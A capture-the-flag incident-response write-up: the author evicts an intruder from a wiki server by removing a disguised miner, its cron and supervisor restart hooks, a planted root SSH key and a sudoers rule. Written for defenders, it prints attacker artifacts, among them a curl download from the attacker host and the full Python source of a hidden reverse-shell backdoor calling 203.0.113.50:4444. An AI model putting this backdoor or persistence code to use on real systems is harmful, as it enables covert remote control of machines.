# Night Shift - writeup

**Category:** Responder
**Auteur :** Simple0x0
**Points :** 350
**Description**
TeamWiki, alerte de supervision

L'hôte du wiki tourne à pleine charge CPU depuis 03h12 et l'outil de supervision a signalé un port inhabituel ouvert. Quelqu'un s'est connecté pendant la nuit.

Vous êtes l'administrateur système de garde. Évincez complètement l'intrus : le processus, le point d'entrée, ce qu'il a laissé derrière lui, et toute porte dérobée. Le wiki doit rester disponible, ainsi que tout ce que l'équipe fait légitimement tourner sur cet hôte.

Accès
SSH: admin : N1ghtSh1ft#2026


## Summary

An intruder logged into the team wiki server by guessing a password that was too weak, then installed a fake cryptocurrency miner disguised as a system task, with two mechanisms to make it restart automatically if stopped. They also left extra access behind to come back later, and opened an unnecessary listening port. Everything had to be removed without ever stopping the wiki.

## What the investigation shows

```bash
root@wiki-prod:/home/admin# tail -n 50 /var/log/auth.log

Nov 25 03:12:05 wiki-prod sshd[7046]: Accepted password for svc-backup from 203.0.113.50 port 40112 ssh2
Nov 25 03:12:06 wiki-prod sshd[7125]: pam_unix(sshd:session): session opened for user svc-backup(uid=1003) by (uid=0)
Nov 25 03:13:02 wiki-prod sudo: svc-backup : TTY=pts/0 ; PWD=/home/svc-backup ; USER=root ; COMMAND=/usr/bin/tee /etc/sudoers.d/90-svc
Nov 25 03:13:40 wiki-prod sudo: svc-backup : TTY=pts/0 ; PWD=/home/svc-backup ; USER=root ; COMMAND=/usr/bin/tee /etc/cron.d/sysstat-helper
Nov 25 03:14:31 wiki-prod sshd[5540]: Accepted publickey for root from 203.0.113.50 port 40188 ssh2: ED25519 SHA256:backup-sync-edge
Nov 25 18:02:11 wiki-prod sshd[4652]: Accepted publickey for deploy from 10.0.4.17 port 51322 ssh2: ED25519 SHA256:legit
```

The authentication log shows nearly 400 failed password attempts from the same address, then a successful login to the `svc-backup` account at 03:12: its password was too weak to resist these attempts. 

![Screenshot: excerpt from the authentication log showing the attempts followed by the successful login](image/01-journal-auth.png)


That account's command history (`~/svc-backup/.bash_history`) then shows the attacker granting themselves extra access.
```python
root@wiki-prod:/# cd /home
root@wiki-prod:/home# ls
admin  deploy  ndh-verify  svc-backup
root@wiki-prod:/home# cd svc-backup/
root@wiki-prod:/home/svc-backup# ls
root@wiki-prod:/home/svc-backup# ls -la
total 16
drwxr-xr-x. 1 svc-backup svc-backup   88 Nov 23 14:58 .
drwxr-xr-x. 1 root       root         10 Nov 23 14:58 ..
-rw-------. 1 svc-backup svc-backup  234 Nov 23 14:58 .bash_history
-rw-r--r--. 1 svc-backup svc-backup  220 May  7  2026 .bash_logout
-rw-r--r--. 1 svc-backup svc-backup 3526 May  7  2026 .bashrc
-rw-r--r--. 1 svc-backup svc-backup  807 May  7  2026 .profile
drwx------. 1 svc-backup svc-backup   30 Nov 23 14:58 .ssh
root@wiki-prod:/home/svc-backup# cat .bash_history 
id
uname -a
curl -s http://203.0.113.50/k.sh -o /tmp/k.sh
sudo tee /etc/sudoers.d/90-svc
mkdir -p /root/.ssh
cat /tmp/k.pub >> /root/.ssh/authorized_keys
sudo tee /etc/cron.d/sysstat-helper
/usr/local/lib/.kworker-launch
rm /tmp/k.sh
root@wiki-prod:/home/svc-backup# 
```

Reviewing the running process
```bash
root@wiki-prod:/home/svc-backup# ps auxf | grep kworker
root          24 30.0  0.0   4316  3244 ?        RNs  18:53   2:27  |   |   \_ kworker/u8:7-ev /usr/local/lib/.kworker-helper
root        2573  0.0  0.0   3340  1672 pts/1    S+   19:02   0:00  |                               \_ grep kworker
root@wiki-prod:/home/svc-backup# 
```

```bash
root@wiki-prod:/home/svc-backup# file /usr/local/lib/.kworker-helper
/usr/local/lib/.kworker-helper: Bourne-Again shell script, ASCII text executable
root@wiki-prod:/home/svc-backup# supervisorctl status
backup-agent                     RUNNING   pid 13, uptime 0:10:31
cron                             RUNNING   pid 14, uptime 0:10:31
dbus-helper                      RUNNING   pid 15, uptime 0:10:31
netcheck                         RUNNING   pid 16, uptime 0:10:31
sshd                             RUNNING   pid 17, uptime 0:10:31
wiki                             RUNNING   pid 21, uptime 0:10:31
root@wiki-prod:/home/svc-backup# 
```

A process with a name imitating a normal kernel task is actually running from a hidden folder, and the process supervisor shows a program (`dbus-helper`) that has no business being on this machine.

![Screenshot: process list and supervisor status with the fake miner highlighted](image/02-processus-suspect.png)

## Weaknesses found and how they were fixed

### 1. The fake miner and its automatic restarts

A program imitating a system process ran continuously, and two mechanisms restarted it as soon as it was stopped: a cron job and a supervised watchdog program. 


First Machanism
```bash
root@wiki-prod:/home/svc-backup# cat /etc/cron.d/sysstat-helper
# sysstat collection
* * * * * root pgrep -f '[.]kworker-helper' >/dev/null || /usr/local/lib/.kworker-launch >/dev/null 2>&1

root@wiki-prod:/home/svc-backup# cat /usr/local/lib/.kworker-launch
#!/bin/bash
# Starts the worker under a kernel-thread looking name, at the lowest priority.
pgrep -f '[.]kworker-helper' >/dev/null && exit 0
cd /
```

Second machanism
```bash

root@wiki-prod:/home/svc-backup# cat /etc/supervisor/conf.d/dbus-helper.conf
[program:dbus-helper]
command=/bin/bash /usr/local/lib/.dbus-watch
autorestart=true

root@wiki-prod:/home/svc-backup# cat /usr/local/lib/.dbus-watch
#!/bin/bash
# Watchdog: restarts the worker helper whenever it is missing.
while :; do
  pgrep -f '[.]kworker-helper' >/dev/null || /usr/local/lib/.kworker-launch &
  sleep 5
done
```

Both had to be removed before stopping the program itself, or it came straight back.
```bash
root@wiki-prod:/home/svc-backup# supervisorctl stop dbus-helper
dbus-helper: stopped
root@wiki-prod:/home/svc-backup# rm /etc/supervisor/conf.d/dbus-helper.conf /etc/cron.d/sysstat-helper
root@wiki-prod:/home/svc-backup# supervisorctl update
dbus-helper: stopped
dbus-helper: removed process group
root@wiki-prod:/home/svc-backup# pkill -f kworker
```

Finally delete the remainings
```bash
root@wiki-prod:/home/svc-backup# rm -f /usr/local/lib/.kworker-helper /usr/local/lib/.kworker-launch /usr/local/lib/.dbus-watch /var/tmp/.pool.log
root@wiki-prod:/home/svc-backup# 
```
![Screenshot: the miner and its two restart mechanisms removed](image/03-correction-miner.png)

Verification:
![Screenshot: first fix applied](image/First_fix.png)


### 2. The weak password

The `svc-backup` account accepted a password that was easy to guess over a remote connection. It was locked, and password login disabled for that account.

```bash
root@wiki-prod:/home/svc-backup# passwd -l svc-backup
passwd: password changed.
```

Verification:
![Screenshot: second fix applied](image/Second_fix.png)


### 3. Access left behind by the intruder

A connection key belonging to the attacker had been added to the authorized access of the `svc-backup` account and the administrator account, and a rule gave `svc-backup` passwordless administrator rights. This access was removed.

```bash
Nov 25 03:14:31 wiki-prod sshd[5540]: Accepted publickey for root from 203.0.113.50 port 40188 ssh2: ED25519 SHA256:backup-sync-edge
Nov 25 18:02:11 wiki-prod sshd[4652]: Accepted publickey for deploy from 10.0.4.17 port 51322 ssh2: ED25519 SHA256:legit
```

```bash
root@wiki-prod:/home/svc-backup# ls -la /home/svc-backup/.ssh/authorized_keys
-rw-------. 1 svc-backup svc-backup 102 Nov 23 14:58 /home/svc-backup/.ssh/authorized_keys
root@wiki-prod:/home/svc-backup# cat /home/svc-backup/.ssh/authorized_keys
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIKMJGqxEZ0XOF4ACtwoOJqz2HrfVKjM7Ytx1fZQxJIw3 backup-sync@cdn-edge
root@wiki-prod:/home/svc-backup# cat /root/.ssh/authorized_keys
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIKMJGqxEZ0XOF4ACtwoOJqz2HrfVKjM7Ytx1fZQxJIw3 backup-sync@cdn-edge
root@wiki-prod:/home/svc-backup# sudo truncate -s 0 /home/svc-backup/.ssh/authorized_keys
root@wiki-prod:/home/svc-backup# cat /home/svc-backup/.ssh/authorized_keys
root@wiki-prod:/home/svc-backup# rm -f /root/.ssh/authorized_keys /etc/sudoers.d/90-svc
root@wiki-prod:/home/svc-backup# /root/.ssh/authorized_keys
bash: /root/.ssh/authorized_keys: No such file or directory
root@wiki-prod:/home/svc-backup# 
```
![Screenshot: third fix applied](image/third_fix.png)


### 4. A port left open for no reason

A small program was listening on an unnecessary network port, placed there by the intruder.

Finding out what was still running
```bash
root@wiki-prod:/home/svc-backup# sudo ss -tlnp | grep LISTEN
LISTEN 0      2048         0.0.0.0:8080       0.0.0.0:*                                   
LISTEN 0      128          0.0.0.0:22         0.0.0.0:*    users:(("sshd",pid=17,fd=3))   
LISTEN 0      5            0.0.0.0:4444       0.0.0.0:*    users:(("python3",pid=16,fd=3))
LISTEN 0      4096      127.0.0.11:44833      0.0.0.0:*                                   
LISTEN 0      128             [::]:22            [::]:*    users:(("sshd",pid=17,fd=4))   
root@wiki-prod:/home/svc-backup# sudo ss -tulnp | grep :4444
tcp   LISTEN 0      5            0.0.0.0:4444       0.0.0.0:*    users:(("python3",pid=16,fd=3))
root@wiki-prod:/home/svc-backup# ps -fp 16
UID          PID    PPID  C STIME TTY          TIME CMD
root          16       7  0 18:53 ?        00:00:00 /usr/bin/python3 /usr/local/lib/.netcheck.py
root@wiki-prod:/home/svc-backup# 
```

Services
```bash
root@wiki-prod:/home/svc-backup# ls /etc/supervisor/conf.d/ 
backup-agent.conf  base.conf  netcheck.conf
root@wiki-prod:/home/svc-backup# 

root@wiki-prod:/home/svc-backup# cat /usr/local/lib/.netcheck.py
import os
import socket
import subprocess
import threading
import time

C2_HOST = "203.0.113.50"
C2_PORT = 4444


def callback():
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((C2_HOST, C2_PORT))
            os.dup2(s.fileno(), 0)
            os.dup2(s.fileno(), 1)
            os.dup2(s.fileno(), 2)
            subprocess.call(["/bin/sh", "-i"])
        except OSError:
            pass
        time.sleep(300)


threading.Thread(target=callback, daemon=True).start()

server = socket.socket()
server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
server.bind(("0.0.0.0", 4444))
```

Solution
Stop the service and remove the files
```bash
root@wiki-prod:/home/svc-backup# sudo supervisorctl stop netcheck
netcheck: stopped
root@wiki-prod:/home/svc-backup# rm /etc/supervisor/conf.d/netcheck.conf
root@wiki-prod:/home/svc-backup# upervisorctl update
bash: upervisorctl: command not found
root@wiki-prod:/home/svc-backup# supervisorctl update
netcheck: stopped
netcheck: removed process group
root@wiki-prod:/home/svc-backup# rm -f /usr/local/lib/.netcheck.py
root@wiki-prod:/home/svc-backup# 
```

![Screenshot: fix applied, no trace of the intruder left](image/04-correction-acces.png)

## Verification

Once all four points were fixed, the challenge's verification page shows all four checks green, and the wiki remained accessible normally throughout the operation.

![Screenshot: all four verification checks green](image/05-verification-ok.png)

## Flag

`NDH{...}` (shown as an example only; each instance has its own flag)

## Tools used

- `ssh` to connect to the machine
- `less` to read the logs
- `ps`, `supervisorctl`, `ss` to find and stop the intruder's processes
- `file` to confirm a kernel-sounding name was actually a shell script
- editing `/etc/cron.d` and the supervisor configuration to remove the restart mechanisms
- `passwd` and editing `authorized_keys` / `sudoers` to close the access left behind
